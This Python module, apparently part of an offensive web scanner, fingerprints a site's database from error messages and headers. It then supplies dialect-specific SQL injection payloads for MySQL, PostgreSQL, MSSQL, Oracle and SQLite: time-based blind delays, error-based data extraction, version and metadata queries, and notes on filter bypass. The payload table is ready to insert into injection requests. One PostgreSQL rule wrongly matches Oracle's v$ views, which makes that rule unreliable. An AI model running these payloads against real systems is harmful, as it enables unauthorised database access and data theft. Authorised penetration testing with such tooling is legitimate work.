"""数据库指纹与方言模块 —— 先判 DBMS, 再按方言出 payload。

## 为什么需要它

``rangers/tools/payloadgen.py`` 的 SQLi 阶梯恒为 MySQL 语法 (``SLEEP()`` / ``updatexml``
/ ``extractvalue`` / ``information_schema``)。打 PostgreSQL / MSSQL / Oracle / SQLite 时:

- 一半 payload 语法根本不成立 —— 得到的是"语法错"而不是"注入生效", 既浪费请求配额,
  又给判定阶段制造噪声 (报错率虚高, 验证器还要多做无谓反证);
- 真正管用的方言 payload (MSSQL ``WAITFOR DELAY``、PG ``pg_sleep()`` + ``CAST(... AS INT)``、
  Oracle ``dbms_pipe.receive_message``、SQLite 重查询) 一点机会都没有。

本模块只做两件事, 都很便宜、都不碰网络:

1. ``fingerprint()`` —— 从**已经拿到的响应**里读低成本信号, 给出 DBMS 判定 + 置信度;
2. ``DIALECTS`` —— 方言片段表, 供 payload 生成按方言取片段 (``sleep`` / ``sleep_zero``
   / ``error_based`` / ``concat`` / ``substring`` / ``version`` / ``limit`` ...)。

## 判定权重策略(为什么这么判)

证据按"这条文案/形态是不是某个产品专属的"分层, 权重 = 该证据**单独出现**时有多接近确证:

| 权重 | 证据类型 | 例子 | 置信度 |
| --- | --- | --- | --- |
| 100 | 数据库自身的报错文案(措辞由产品私有) | ``You have an error in your SQL syntax`` | high |
| 95 | 产品专属错误号 / 驱动函数名 | ``ORA-01756``、``sqlite3.OperationalError`` | high |
| 80 | 产品名 **+ 版本号** 回显 | ``PostgreSQL 16.1``、``Oracle Database 19c`` | high |
| 60 | 中等形态: 错误号样式、客户端 SQL 片段 | ``#1062``、``v$version`` | medium |
| 45 | **裸版本号**形态(没有产品名陪绑) | ``8.0.35``、``3.45.1`` | medium |
| 25 | **响应头**里直接出现数据库产品名 | ``Server: MySQL`` | low |
| 5 | **仅出现产品名**(可能只是文章/文档在提它) | "Oracle Database 是甲骨文公司…" | low |

四条铁律:

1. **不动手猜**。没有任何证据 → ``dbms="unknown"`` / ``confidence="low"`` / ``signals=[]``
   / ``source="none"``。裸版本号只到 medium: ``8.0.35`` 这种串在版本号海洋里到处都是
   (前端库、中间件、镜像 tag), 单独见到不足以给 high。
2. **框架线索不是数据库证据**。``x-powered-by: PHP/7.4``、``PHPSESSID``、``JSESSIONID``
   只说明运行时/容器; 它们一律进 ``hints``(候选线索), **不给 dbms 判定**, 写进 ``signals``
   时明确标注"这是运行时/框架线索, 不是数据库证据"。别把 Web 框架当成数据库确认。
3. **冲突要留痕**。同一批输入里出现两个方言的中高权重证据(网关/多后端/复制来的报错页
   很常见) → 取最强那个、``conflict=True``、并在 ``signals`` 里追加一条 ``conflict:``
   说明, 交给后续验证或人工复核; 绝不静默挑一个。
4. **零延时对照是硬要求**。每个方言的 ``sleep`` 都配 ``sleep_zero``: 时间盲注必须成对采样,
   否则观测到的延迟可能只是网络抖动或服务端 GC(判定逻辑见 ``core/validation.py``)。
"""

from __future__ import annotations

import re
from dataclasses import dataclass, field

# --------------------------------------------------------------------------------------
# 常量: 方言枚举与权重
# --------------------------------------------------------------------------------------
DBMS_UNKNOWN = "unknown"

# 并列时的定序(也决定冲突场景谁"最强"): 只是**确定性**, 不代表更可信。
DBMS_PRIORITY: tuple[str, ...] = ("mysql", "postgresql", "mssql", "oracle", "sqlite")

W_ERROR = 100        # 产品私有报错文案
W_ERROR_CODE = 95    # 产品私有错误号 / 驱动函数名
W_BANNER = 80        # 产品名 + 版本号
W_CODE = 60          # 中等形态: 错误号样式 / 客户端 SQL 片段
W_VERSION = 45       # 裸版本号
W_HEADER_DBMS = 25   # 响应头里出现数据库产品名
W_HEADER_HINT = 15   # 响应头里的运行时/框架线索(不进 dbms 判定)
W_MENTION = 5        # 仅出现产品名

CONF_HIGH_FLOOR = 80    # >= 80 → high
CONF_MEDIUM_FLOOR = 40  # >= 40 → medium, 其余非零 → low
CONFLICT_FLOOR = 60     # 第二个方言的最高权重达到这个线 → 记为冲突

# --------------------------------------------------------------------------------------
# 方言片段表
# --------------------------------------------------------------------------------------
# 所有值都是**可直接拼进 payload 的片段**, 占位符:
#   {n} 秒数 / 行数   {m} 偏移   {expr} 取值表达式   {a} {b} 待拼接的两段
# 五个方言的键集合完全一致(见 REQUIRED_DIALECT_KEYS); 与方言相关的坑写在 *_note 里,
# 生成 payload 时请**同时看 note**, 否则会踩 NULL 吞串、WAITFOR 不能进子查询这类坑。
REQUIRED_DIALECT_KEYS: frozenset[str] = frozenset({
    "comment", "version", "sleep", "sleep_zero", "concat", "error_based",
    "substring", "boolean_and",
    # 以下是本模块补充的键(同样五个方言都有):
    "comment_block", "version_note", "sleep_note", "concat_note",
    "error_note", "substring_note", "limit", "limit_note",
})

DIALECTS: dict[str, dict[str, str]] = {
    "mysql": {
        "comment": "-- -",
        "comment_block": "/**/",
        "version": "version()",
        "version_note": "`@@version` / `@@version_comment` 亦可, 5.x 与 8.x 都支持; "
                        "无回显时可用报错注入把它带出来。",
        "sleep": "SLEEP({n})",
        "sleep_zero": "SLEEP(0)",
        "sleep_note": "必须与 sleep_zero 成对采样; `BENCHMARK({n}000000,SHA1('x'))` 是备选, "
                      "但 CPU 抢占下抖动更大。",
        "concat": "concat({a},{b})",
        "concat_note": "`concat()` 遇 NULL 返回 NULL, 用 IFNULL/COALESCE 兜底;"
                       "`concat_ws()` 会跳过 NULL。",
        "error_based": "updatexml(1,concat(0x7e,{expr}),1)",
        "error_note": "`updatexml`/`extractvalue` 需 5.1+ 且回显报错文案; 8.x 被过滤时备选 "
                      "`exp(~({expr}))`、`GTID_SUBSET` 与 floor(rand(0)*2) 分组报错。",
        "substring": "substr({expr},{pos},1)",
        "substring_note": "`mid()` / `substring()` 等价; 大小写敏感与否取决于列的 collation。",
        "boolean_and": "AND 1=1",
        "limit": "LIMIT {n} OFFSET {m}",
        "limit_note": "也支持 `LIMIT {m},{n}`(offset,count 顺序, 容易记反)。",
    },
    "postgresql": {
        "comment": "--",
        "comment_block": "/**/",
        "version": "version()",
        "version_note": "`version()` 返回 'PostgreSQL 16.1 on x86_64…'; 更精确可用 "
                        "`current_setting('server_version_num')`。",
        "sleep": "pg_sleep({n})",
        "sleep_zero": "pg_sleep(0)",
        "sleep_note": "`pg_sleep()` 返回 void, 必须放在能取值的位置(`AND pg_sleep(5) IS NULL` "
                      "或 `(SELECT pg_sleep(5))`), 裸放会语法错; 堆叠语句靠 `;`。",
        "concat": "{a}||{b}",
        "concat_note": "`||` 遇 NULL 返回 NULL; `concat()` 函数会忽略 NULL; `||` 也用于数组/JSON。",
        "error_based": "cast({expr} as int)",
        "error_note": "报 `invalid input syntax for type integer` 并带出子查询结果; "
                      "文本型目标可换 `cast({expr} as uuid)`。",
        "substring": "substr({expr},{pos},1)",
        "substring_note": "`substr` 与 `substring({expr} from {pos} for 1)` 等价; 越界返回空串。",
        "boolean_and": "AND 1=1",
        "limit": "LIMIT {n} OFFSET {m}",
        "limit_note": "标准语法 `FETCH FIRST {n} ROWS ONLY` 同样可用。",
    },
    "mssql": {
        "comment": "--",
        "comment_block": "/**/",
        "version": "@@version",
        "version_note": "`@@version` 返回完整版本串(含 Windows 版本); 更干净的是 "
                        "`(SELECT SERVERPROPERTY('productversion'))`。",
        "sleep": "WAITFOR DELAY '0:0:{n}'",
        "sleep_zero": "WAITFOR DELAY '0:0:0'",
        "sleep_note": "`WAITFOR` 只能作独立语句, 塞不进子查询/函数位置 —— 需要堆叠查询(`;`); "
                      "亚秒级可写 '0:0:0.5'。",
        "concat": "{a}+{b}",
        "concat_note": "`+` 遇 NULL 返回 NULL 且要求可加类型, 数字要先 CAST 成 varchar; "
                       "相邻字符串字面量不会自动连接。",
        "error_based": "convert(int,{expr})",
        "error_note": "回显 `Conversion failed when converting …`, 文案里带出子查询结果; "
                      "等价写法 `cast({expr} as int)`。",
        "substring": "substring({expr},{pos},1)",
        "substring_note": "MSSQL 没有 `substr` 别名, 且 `substring` 必须三参数; 越界返回空串。",
        "boolean_and": "AND 1=1",
        "limit": "TOP {n}",
        "limit_note": "`TOP` 必须紧跟 `SELECT`; 2012+ 也可 `OFFSET {m} ROWS FETCH NEXT {n} ROWS ONLY`"
                      "(需配 ORDER BY)。",
    },
    "oracle": {
        "comment": "--",
        "comment_block": "/**/",
        "version": "(SELECT banner FROM v$version WHERE ROWNUM=1)",
        "version_note": "取法: `banner` 在 `v$version` 视图里(需 SELECT 权限), 一行一个组件, "
                        "`ROWNUM=1` 通常拿到 'Oracle Database 19c …' 那条; 无权限时备选 "
                        "`(SELECT version FROM v$instance)`。",
        "sleep": "dbms_pipe.receive_message(('a'),{n})",
        "sleep_zero": "dbms_pipe.receive_message(('a'),0)",
        "sleep_note": "`dbms_pipe.receive_message` 秒级延时, 需 EXECUTE 权限(12c+ 常被收紧, "
                      "拿不到权限时退化为重查询或 `dbms_lock.sleep({n})`); 第一个参数是管道名, "
                      "对端不存在也照样等满 {n} 秒。必须放在可求值位置。",
        "concat": "{a}||{b}",
        "concat_note": "`||` 把 NULL 当空串(Oracle 不吞整串), 这点与 MySQL/PG 不同; "
                       "`concat()` 只接受两个参数。",
        "error_based": "utl_inaddr.get_host_name({expr})",
        "error_note": "11g 需权限、12c+ 常报 `ORA-24247`(ACL); 备选 XMLType 报错 "
                      "`(SELECT upper(XMLType(chr(60)||chr(58)||{expr}||chr(62))) FROM dual)` "
                      "与 `ctxsys.drithsx.sn`。",
        "substring": "substr({expr},{pos},1)",
        "substring_note": "`substr` / `substrb`(字节) / `substrc`(字符) 在多字节编码下结果不同; "
                          "注意 Oracle 里空串等于 NULL。",
        "boolean_and": "AND 1=1",
        "limit": "ROWNUM<={n}",
        "limit_note": "11g 及以下靠 `ROWNUM<={n}`(小心 ORDER BY 与 ROWNUM 的执行顺序陷阱); "
                      "12c+ 用 `OFFSET {m} ROWS FETCH NEXT {n} ROWS ONLY`。",
    },
    "sqlite": {
        "comment": "--",
        "comment_block": "/**/",
        "version": "sqlite_version()",
        "version_note": "也可 `sqlite_source_id()`; 没有 information_schema, 元数据全在 "
                        "`sqlite_master`(`name` / `sql` 两列最有用)。",
        "sleep": "(SELECT count(*) FROM (WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL "
                 "SELECT x+1 FROM c WHERE x<{n}00000) SELECT x FROM c))",
        "sleep_zero": "(SELECT count(*) FROM (WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL "
                      "SELECT x+1 FROM c WHERE x<1) SELECT x FROM c))",
        "sleep_note": "SQLite 没有内置延时函数(没有 SLEEP/pg_sleep/WAITFOR), 时间盲注只能用"
                      "**重查询**堆 CPU: 上面是 WITH RECURSIVE 造 {n}00000 行的计数, "
                      "{n}=5 → 50 万行约 0.5~2s; 另一个常用堆法是 `randomblob(100000000)` "
                      "(造大 blob 撑 CPU/内存)。无论用哪种, "
                      "都必须先用 sleep_zero(上界 1 行≈0 秒)对照, 并按目标 CPU 校准倍数, "
                      "否则结论等同猜。",
        "concat": "{a}||{b}",
        "concat_note": "`||` 遇 NULL 返回 NULL; 数字会隐式转文本; 也可 `printf('%s%s',{a},{b})`。",
        "error_based": "无经典报错注入",
        "error_note": "SQLite 语法层面就没有 updatexml/extractvalue/类型转换这类报错回显, "
                      "所以这里的值是说明而非片段, **不要拼进 payload**; 取数据靠布尔盲注、"
                      "UNION 与重查询时间盲注(sqlite_master 拿表结构)。若目标是把 SQLite 的"
                      "报错原文直接吐回来(命令行/Python sqlite3 直连), 那段文案可用于指纹。",
        "substring": "substr({expr},{pos},1)",
        "substring_note": "`substr`/`substring` 同义; 取字节可用 `hex()` 或 `substr(hex(...),…)`。",
        "boolean_and": "AND 1=1",
        "limit": "LIMIT {n} OFFSET {m}",
        "limit_note": "也支持 `LIMIT {m},{n}`。",
    },
}


@dataclass(frozen=True)
class DbFingerprint:
    """一次数据库指纹判定结果(纯数据, 无 IO)。"""

    dbms: str                 # mysql | postgresql | mssql | oracle | sqlite | unknown
    confidence: str           # high | medium | low
    signals: list[str]        # 命中的具体证据: 原文片段 + 来源分类 + 权重
    source: str               # error | response | header | none(最高权重证据的来源)
    conflict: bool = False    # 同批输入里存在两个方言的中高权重证据
    version: str = ""         # 判胜方言命中到的版本号(可能为空)
    hints: list[str] = field(default_factory=list)
    # ↑ hints: 运行时/框架线索(PHP、ASP.NET、Java 容器...), **不是数据库证据**,
    #   只用于技术栈画像与优先级猜测, 不要拿来替代 dbms。

    @property
    def is_known(self) -> bool:
        return self.dbms != DBMS_UNKNOWN

    @property
    def dialect(self) -> dict[str, str]:
        """判胜方言的片段表; unknown 时返回空表(调用方回退到既有 MySQL 阶梯)。"""
        return dialect_for(self.dbms)


# --------------------------------------------------------------------------------------
# 规则表
# --------------------------------------------------------------------------------------
@dataclass(frozen=True)
class _Rule:
    dbms: str            # 命中的方言; 空字符串 = 只是线索, 不进 dbms 判定
    kind: str            # error | error_code | banner | version | code | mention | hint
    source: str          # error | response | header
    weight: int
    pattern: str
    label: str
    requires: tuple[str, ...] = ()   # 同批输入里还必须同时命中的其它正则(共现条件)
    note: str = ""                   # 追加说明(写进 signals)
    hint: str = ""                   # 非空 = 运行时/框架线索文案


_TEXT_RULES: tuple[_Rule, ...] = (
    # ------------------------------- MySQL -------------------------------
    _Rule("mysql", "error", "error", W_ERROR,
          r"You have an error in your SQL syntax", "MySQL 经典报错文案"),
    _Rule("mysql", "error", "error", W_ERROR,
          r"check the manual that corresponds to your (?:MySQL|MariaDB) server version",
          "MySQL 报错引导语"),
    _Rule("mysql", "error", "error", W_ERROR, r"MySqlException",
          "PHP/PDO 抛出的 MySqlException"),
    _Rule("mysql", "error", "error", W_ERROR_CODE,
          r"SQLSTATE\[42000\]", "SQLSTATE[42000] 与 mysql 同现",
          requires=(r"\bmysql\b",),
          note="SQLSTATE 单独出现不能判方言(几乎所有数据库都会报它), 必须与 mysql 同现才算证据。"),
    _Rule("mysql", "code", "response", W_CODE, r"#1(?:064|062|451)\b",
          "MySQL 错误号样式(#1064/#1062/#1451)"),
    _Rule("mysql", "banner", "response", W_BANNER,
          r"(?:MySQL|MariaDB)[\s/]{1,3}(?:Community\s+Server\s+)?\d+\.\d+(?:\.\d+)?",
          "MySQL/MariaDB 版本回显",
          note="MariaDB 与 MySQL 语法同源, 归到 mysql 方言, 细节差异(如 8.0 才有的窗口函数)需另判。"),
    _Rule("mysql", "version", "response", W_VERSION,
          r"\b(?:5\.[0-7]|8\.[0-4]|10\.\d{1,2})\.\d{1,2}\b",
          "裸版本号(MySQL 5.x/8.x/MariaDB 10.x 形态)",
          note="只有版本号没有产品名, 属中等证据: 版本号串在别处也可能出现。"),
    _Rule("mysql", "mention", "response", W_MENTION, r"\bmariadb\b|\bmysql\b",
          "仅出现产品名",
          note="仅出现产品名, 依据不足, 不作为方言依据(可能只是文章/文档/依赖清单在提它)。"),

    # ----------------------------- PostgreSQL -----------------------------
    _Rule("postgresql", "error", "error", W_ERROR,
          r"PostgreSQL[\s\S]{0,40}?ERROR", "PostgreSQL 报错前缀"),
    _Rule("postgresql", "error", "error", W_ERROR_CODE, r"\bpg_query\b",
          "PHP pg_query 调用失败栈"),
    _Rule("postgresql", "error", "error", W_ERROR_CODE, r"unterminated quoted string",
          "PostgreSQL 未闭合引号报错"),
    _Rule("postgresql", "error", "error", W_ERROR_CODE,
          r"invalid input syntax for\s+\w+", "PostgreSQL 类型转换报错(常被 error_based 触发)"),
    _Rule("postgresql", "error", "error", W_CODE, r"\bpsql[:\s]",
          "psql 客户端字样"),
    _Rule("postgresql", "code", "response", W_CODE, r"\bv\$(?:version|instance)\b|\bpg_catalog\b",
          "PostgreSQL 系统视图/模式片段回显"),
    _Rule("postgresql", "banner", "response", W_BANNER,
          r"PostgreSQL\s+\d+(?:\.\d+)+", "PostgreSQL 版本回显"),
    _Rule("postgresql", "mention", "response", W_MENTION, r"\bpostgres(?:ql)?\b",
          "仅出现产品名",
          note="仅出现产品名, 依据不足, 不作为方言依据(可能只是文章/文档/依赖清单在提它)。"),

    # -------------------------------- MSSQL -------------------------------
    _Rule("mssql", "error", "error", W_ERROR,
          r"Microsoft OLE DB Provider for SQL Server", "MSSQL OLE DB 报错前缀"),
    _Rule("mssql", "error", "error", W_ERROR_CODE, r"Unclosed quotation mark",
          "MSSQL 未闭合引号报错"),
    _Rule("mssql", "error", "error", W_ERROR_CODE, r"Incorrect syntax near",
          "MSSQL 语法报错"),
    _Rule("mssql", "error", "error", W_ERROR, r"(?<!My)SqlException",
          ".NET SqlClient SqlException",
          note="用 (?<!My) 排除 MySqlException, 免得把 MySQL 误判成 MSSQL。"),
    _Rule("mssql", "error", "error", W_ERROR_CODE, r"\bmssql_query\b",
          "PHP mssql_query 调用失败栈"),
    _Rule("mssql", "code", "response", W_CODE, r"Conversion failed when converting",
          "MSSQL CONVERT 报错引导语"),
    _Rule("mssql", "banner", "response", W_BANNER,
          r"Microsoft\s+SQL\s+Server\s+\d{4}", "MSSQL 版本回显"),
    _Rule("mssql", "mention", "response", W_MENTION, r"\bmssql\b|\bsql\s*server\b",
          "仅出现产品名",
          note="仅出现产品名, 依据不足, 不作为方言依据(可能只是文章/文档/依赖清单在提它)。"),

    # ------------------------------- Oracle -------------------------------
    _Rule("oracle", "error_code", "error", W_ERROR_CODE, r"\bORA-\d{5}\b",
          "Oracle 错误号(ORA-xxxxx)"),
    _Rule("oracle", "error", "error", W_BANNER + 5, r"Oracle[\s\S]{0,40}?Driver",
          "Oracle 驱动报错前缀"),
    _Rule("oracle", "error", "error", W_ERROR_CODE, r"quoted string not properly terminated",
          "Oracle 引号未正常结束报错"),
    _Rule("oracle", "error", "error", W_ERROR_CODE,
          r"oracle\.jdbc|\b(?:ojdbc\d*)\b|oracle\.jpub", "JDBC/OJDBC 驱动栈"),
    _Rule("oracle", "code", "response", W_CODE, r"\bv\$(?:version|instance)\b",
          "Oracle 数据字典视图片段回显"),
    _Rule("oracle", "banner", "response", W_BANNER,
          r"Oracle\s+(?:®\s+)?Database\s+\d{1,2}[a-z]{0,2}\b", "Oracle 版本回显",
          note="要求产品名后面真的跟着版本(19c 这种), 避免把'甲骨文公司'的正文误判成 Oracle。"),
    _Rule("oracle", "mention", "response", W_MENTION, r"\boracle\b",
          "仅出现产品名",
          note="仅出现产品名, 依据不足, 不作为方言依据(可能只是文章/文档/依赖清单在提它)。"),

    # ------------------------------- SQLite -------------------------------
    _Rule("sqlite", "error", "error", W_ERROR, r"SQLite3::", "PHP SQLite3 类报错前缀"),
    _Rule("sqlite", "error", "error", W_ERROR, r"sqlite3\.OperationalError",
          "Python sqlite3 异常"),
    _Rule("sqlite", "error", "error", W_ERROR_CODE, r"SQL logic error",
          "SQLite 通用报错文案"),
    _Rule("sqlite", "error", "error", W_ERROR_CODE,
          r"near\s+[\"'].{0,60}?[\"']\s*:\s*syntax\s+error", "SQLite `near \"…\": syntax error` 报错"),
    _Rule("sqlite", "code", "response", W_CODE, r"\bsqlite_master\b|\bsqlite_temp_master\b",
          "SQLite 元数据表名回显"),
    _Rule("sqlite", "banner", "response", W_BANNER,
          r"SQLite3?\s+(?:version\s+)?\d+\.\d+\.\d+", "SQLite 版本回显"),
    _Rule("sqlite", "version", "response", W_VERSION, r"\b3\.\d{2}\.\d{1,2}\b",
          "裸版本号(SQLite 3.x 形态)",
          note="只有版本号没有产品名, 属中等证据: 版本号串在别处也可能出现。"),
    _Rule("sqlite", "mention", "response", W_MENTION, r"\bsqlite3?\b",
          "仅出现产品名",
          note="仅出现产品名, 依据不足, 不作为方言依据(可能只是文章/文档/依赖清单在提它)。"),
)

# 响应头规则: **只看响应头**, 不参与正文匹配(正文里的 `Server: nginx` 之类没有意义)。
# 头里直接出现数据库产品名 → 算弱方言证据(low); 只是运行时/框架名 → 只当技术栈线索。
_HEADER_RULES: tuple[_Rule, ...] = (
    _Rule("mysql", "hint", "header", W_HEADER_DBMS,
          r"server:[^\n]*(?:mysql|mariadb)", "响应头 Server 出现数据库产品名"),
    _Rule("postgresql", "hint", "header", W_HEADER_DBMS,
          r"server:[^\n]*postgres", "响应头 Server 出现数据库产品名"),
    _Rule("mssql", "hint", "header", W_HEADER_DBMS,
          r"server:[^\n]*sql\s*server", "响应头 Server 出现数据库产品名"),
    _Rule("oracle", "hint", "header", W_HEADER_DBMS,
          r"server:[^\n]*oracle", "响应头 Server 出现数据库产品名"),
    _Rule("sqlite", "hint", "header", W_HEADER_DBMS,
          r"server:[^\n]*sqlite", "响应头 Server 出现数据库产品名"),

    _Rule("", "hint", "header", W_HEADER_HINT,
          r"x-powered-by:[^\n]*php", "x-powered-by: PHP",
          hint="PHP 运行时(常见搭配 mysql/mariadb, 但也长连 PG/MSSQL)"),
    _Rule("", "hint", "header", W_HEADER_HINT,
          r"x-powered-by:[^\n]*asp\.?net|x-aspnet-version:", "x-powered-by: ASP.NET",
          hint="ASP.NET 运行时(常见搭配 mssql, 但不是数据库证据)"),
    _Rule("", "hint", "header", W_HEADER_HINT,
          r"server:[^\n]*microsoft-iis", "Server: Microsoft-IIS",
          hint="IIS/Windows 平台(常见搭配 mssql, 但不是数据库证据)"),
    _Rule("", "hint", "header", W_HEADER_HINT, r"set-cookie:[^\n]*phpsessid",
          "Set-Cookie: PHPSESSID",
          hint="PHP 会话(常见搭配 mysql/mariadb, 但不是数据库证据)"),
    _Rule("", "hint", "header", W_HEADER_HINT, r"set-cookie:[^\n]*jsessionid",
          "Set-Cookie: JSESSIONID",
          hint="Java 容器会话(与数据库类型无关, 仅技术栈画像)"),
    _Rule("", "hint", "header", W_HEADER_HINT,
          r"set-cookie:[^\n]*(?:aspsessionid|asp\.net_sessionid)", "Set-Cookie: ASP 会话",
          hint="ASP/IIS 会话(常见搭配 mssql, 但不是数据库证据)"),
)

_COMPILED_TEXT: tuple[tuple[_Rule, re.Pattern[str]], ...] = tuple(
    (r, re.compile(r.pattern, re.IGNORECASE | re.DOTALL)) for r in _TEXT_RULES)
_COMPILED_HEADER: tuple[tuple[_Rule, re.Pattern[str]], ...] = tuple(
    (r, re.compile(r.pattern, re.IGNORECASE)) for r in _HEADER_RULES)

_VERSION_RX = re.compile(r"\d+(?:\.\d+)*")


@dataclass(frozen=True)
class _Hit:
    rule: _Rule
    snippet: str


# --------------------------------------------------------------------------------------
# 引擎
# --------------------------------------------------------------------------------------
def fingerprint(*, texts: list[str] | None = None,
                headers: dict[str, str] | None = None) -> DbFingerprint:
    """从已有响应文本/响应头里判定后端 DBMS(纯函数, 不发包)。

    :param texts: 响应正文、报错页、堆栈、SQL 回显等任意文本片段(可为 None/空)。
    :param headers: 响应头字典(键名大小写不敏感)。
    :return: :class:`DbFingerprint`。**没有任何证据时返回 unknown/low/[]/none**, 绝不猜。

    判定流程: 收集命中 → 去重 → 按权重排序 → 若同一 dbms 已有更强证据则丢弃"仅出现产品名"
    这类弱证据 → 取权重最高者为结论(并列时按 ``DBMS_PRIORITY`` 定序) → 第二个方言权重
    达到 ``CONFLICT_FLOOR`` 则记 ``conflict`` 并在 signals 里留一条说明。
    """
    body = _join_texts(texts)
    header_text = _join_headers(headers)

    hits: list[_Hit] = []
    for rule, rx in _COMPILED_TEXT:
        if rule.requires and not all(re.search(p, body, re.IGNORECASE) for p in rule.requires):
            continue
        m = rx.search(body)
        if m is not None:
            hits.append(_Hit(rule=rule, snippet=_snippet(m.group(0))))
    for rule, rx in _COMPILED_HEADER:
        m = rx.search(header_text)
        if m is not None:
            hits.append(_Hit(rule=rule, snippet=_snippet(m.group(0))))

    hits = _dedupe(hits)

    # 同一 dbms 已有更强的非 mention 证据 → "仅出现产品名"不再单列(避免签名噪声)
    strong_dbms = {h.rule.dbms for h in hits if h.rule.dbms and h.rule.kind != "mention"}
    hits = [h for h in hits if not (h.rule.kind == "mention" and h.rule.dbms in strong_dbms)]

    hits.sort(key=lambda h: (-h.rule.weight,
                             DBMS_PRIORITY.index(h.rule.dbms) if h.rule.dbms in DBMS_PRIORITY
                             else len(DBMS_PRIORITY)))

    dbms_hits = [h for h in hits if h.rule.dbms]
    best = dbms_hits[0] if dbms_hits else None
    conflict = False
    if best is not None:
        others = {h.rule.dbms for h in dbms_hits
                  if h.rule.dbms != best.rule.dbms and h.rule.weight >= CONFLICT_FLOOR}
        conflict = bool(others)

    signals = [_render(h) for h in hits]
    if best is not None and conflict:
        rivals = sorted({h.rule.dbms for h in dbms_hits
                         if h.rule.dbms != best.rule.dbms and h.rule.weight >= CONFLICT_FLOOR},
                        key=DBMS_PRIORITY.index)
        detail = ", ".join(
            f"{d}(权重 {max(h.rule.weight for h in dbms_hits if h.rule.dbms == d)})" for d in rivals)
        signals.insert(min(1, len(signals)),
                       f"conflict: 同一批输入里同时命中 {best.rule.dbms}"
                       f"(权重 {best.rule.weight}) 与 {detail}, 已取最强 {best.rule.dbms}, "
                       f"其余证据可能是网关/多后端/复制来的报错页, 需人工复核")

    hints: list[str] = []
    for h in hits:
        if h.rule.hint and h.rule.hint not in hints:
            hints.append(h.rule.hint)

    if best is None:
        return DbFingerprint(dbms=DBMS_UNKNOWN, confidence="low", signals=signals,
                             source="header" if hits else "none",
                             conflict=False, version="", hints=hints)

    return DbFingerprint(
        dbms=best.rule.dbms,
        confidence=_confidence(best.rule.weight),
        signals=signals,
        source=best.rule.source,
        conflict=conflict,
        version=_version_of(dbms_hits, best.rule.dbms),
        hints=hints,
    )


def _join_texts(texts: list[str] | None) -> str:
    if texts is None:
        return ""
    if isinstance(texts, str):        # 容错: 传进来一个裸字符串也当单元素列表
        return texts
    return "\n".join(str(t) for t in texts if t)


def _join_headers(headers: dict[str, str] | None) -> str:
    if not headers:
        return ""
    return "\n".join(f"{k}: {v}" for k, v in headers.items() if k)


def _snippet(text: str, limit: int = 120) -> str:
    """命中原文片段: 折平空白后截断, 保证 signals 可读可粘贴。"""
    flat = " ".join(text.split())
    return flat if len(flat) <= limit else flat[:limit] + "…"


def _dedupe(hits: list[_Hit]) -> list[_Hit]:
    """同一规则在同一批输入里只留一条(重复贴同一段报错不会刷出重复证据)。"""
    seen: set[str] = set()
    out: list[_Hit] = []
    for h in hits:
        key = f"{h.rule.dbms}|{h.rule.pattern}|{h.snippet.lower()}"
        if key in seen:
            continue
        seen.add(key)
        out.append(h)
    return out


def _render(hit: _Hit) -> str:
    r = hit.rule
    if r.hint:
        return (f"[header/hint] 响应头命中「{hit.snippet}」—— {r.hint}"
                f"(运行时/框架线索, 不是数据库证据, 权重 {r.weight})")
    parts = [f"[{r.source}/{r.dbms}] {r.label}: 「{hit.snippet}」"]
    if r.note:
        parts.append(r.note)
    return " ".join(parts) + f"(权重 {r.weight})"


def _confidence(weight: int) -> str:
    if weight >= CONF_HIGH_FLOOR:
        return "high"
    if weight >= CONF_MEDIUM_FLOOR:
        return "medium"
    return "low"


def _version_of(hits: list[_Hit], dbms: str) -> str:
    """取判胜方言命中的版本号(优先版本类证据), 供 CVE 关联使用。"""
    for kind in ("banner", "version"):
        for h in hits:
            if h.rule.dbms == dbms and h.rule.kind == kind:
                m = _VERSION_RX.search(h.snippet)
                if m is not None:
                    return m.group(0)
    return ""


# --------------------------------------------------------------------------------------
# 便捷函数(供 payload 生成/执行器接线)
# --------------------------------------------------------------------------------------
def dialect_for(dbms: str) -> dict[str, str]:
    """取方言片段表; 未知方言返回**空表**, 让调用方回退到既有阶梯(而不是瞎给一种方言)。"""
    return DIALECTS.get((dbms or "").strip().lower(), {})


def render(fragment: str, **values: str) -> str:
    """替换片段里的 ``{n}`` / ``{expr}`` / ``{a}`` 等占位; 未提供的占位保持原样。"""
    out = fragment
    for key, value in values.items():
        out = out.replace("{" + key + "}", str(value))
    return out


def time_pair(dbms: str, seconds: int = 5) -> tuple[str, str]:
    """返回 ``(延时片段, 零延时对照片段)`` —— 时间盲注必须成对采样才判定(见 core/validation)。

    未知方言返回 ``("", "")``: 宁可不给, 也不要拿 MySQL 的 ``SLEEP()`` 去打 PG。
    """
    table = dialect_for(dbms)
    if not table:
        return "", ""
    return render(table["sleep"], n=seconds), table["sleep_zero"]
